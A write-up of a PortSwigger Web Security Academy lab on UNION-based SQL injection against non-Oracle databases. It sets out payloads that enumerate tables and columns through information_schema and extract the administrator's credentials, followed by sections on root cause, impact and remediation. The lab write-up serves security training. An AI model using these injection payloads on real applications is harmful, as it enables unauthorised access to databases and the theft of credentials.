# SQL injection: listing database contents on non-Oracle databases

**Platform:** PortSwigger Web Security Academy  
**Category:** SQL Injection (UNION-based schema enumeration)  
**Lab:** [Listing the database contents on non-Oracle databases](https://portswigger.net/web-security/sql-injection/examining-the-database/lab-listing-database-contents-non-oracle)  
**Objective:** Discover the credential table and its columns, retrieve the administrator password, and log in as administrator.

## Vulnerability overview

The product category filter is vulnerable to UNION-based SQL injection. Query results are reflected in the response, allowing schema information and records from other tables to be retrieved.

## Step 1: Confirm the UNION structure

Intercept a category-filter request in Burp Suite and send it to Repeater. The lab's query returns two text-compatible columns. Confirm this with:

```sql
' UNION SELECT 'abc','def'--
```

## Step 2: Enumerate table names

Query the information schema:

```sql
' UNION SELECT table_name,NULL FROM information_schema.tables--
```

Inspect the response and identify the table that contains user credentials. The table name is generated for the lab instance, so record the exact value returned by your own response rather than assuming a fixed suffix.

## Step 3: Enumerate the table's columns

Replace `users_abcdef` below with the exact table name discovered in the previous step:

```sql
' UNION SELECT column_name,NULL
FROM information_schema.columns
WHERE table_name='users_abcdef'--
```

Identify the exact username and password column names returned by the lab.

## Step 4: Retrieve credentials

Replace the table and column placeholders with the exact identifiers discovered in the previous steps:

```sql
' UNION SELECT username_abcdef,password_abcdef
FROM users_abcdef--
```

Inspect the returned rows and locate the record for the `administrator` user. Use the password obtained from the lab response to log in through the application's login page.

## Result verification

The lab is solved when the application authenticates the session as `administrator`. The table name, column names, and password are instance-specific values and should be documented from the actual response captured during your run.

## Why it works

The `information_schema.tables` and `information_schema.columns` views expose database schema metadata on many non-Oracle database engines. The UNION query makes those values visible in the application's normal response. A subsequent UNION query retrieves the selected credential records.

## Root cause

Untrusted filter input is concatenated into SQL, and the database account/query permits access to schema metadata and credential records beyond what the product-filter feature needs.

## Impact

Depending on database permissions, SQL injection may expose schema details, user records, and authentication secrets. If password values are stored in recoverable plaintext, the risk is especially severe. Production systems should store passwords using a modern password-hashing scheme.

## Remediation

- Use parameterized queries for all user-controlled values.
- Restrict the application's database account to the minimum required tables and operations.
- Never store passwords in plaintext; use a suitable password-hashing algorithm with unique salts.
- Avoid returning raw database results or internal schema details to clients.
- Monitor and test for injection attempts.

## Key learning

Database enumeration is a staged process: identify the query shape, enumerate tables, enumerate columns, retrieve only the required record, then verify the resulting authentication state. Record the actual instance-generated identifiers in your own evidence.

## References

- [PortSwigger lab](https://portswigger.net/web-security/sql-injection/examining-the-database/lab-listing-database-contents-non-oracle)
- [PortSwigger: Examining the database](https://portswigger.net/web-security/sql-injection/examining-the-database)

> Training-lab documentation. Use these techniques only in the authorized PortSwigger lab environment. Do not publish real credentials or session tokens.

## Evidence availability

This is a retrospective write-up for a lab completed earlier. The original screenshot and HTTP request/response capture were not retained. The solution flow is documented for learning purposes; no original evidence is claimed or reproduced.
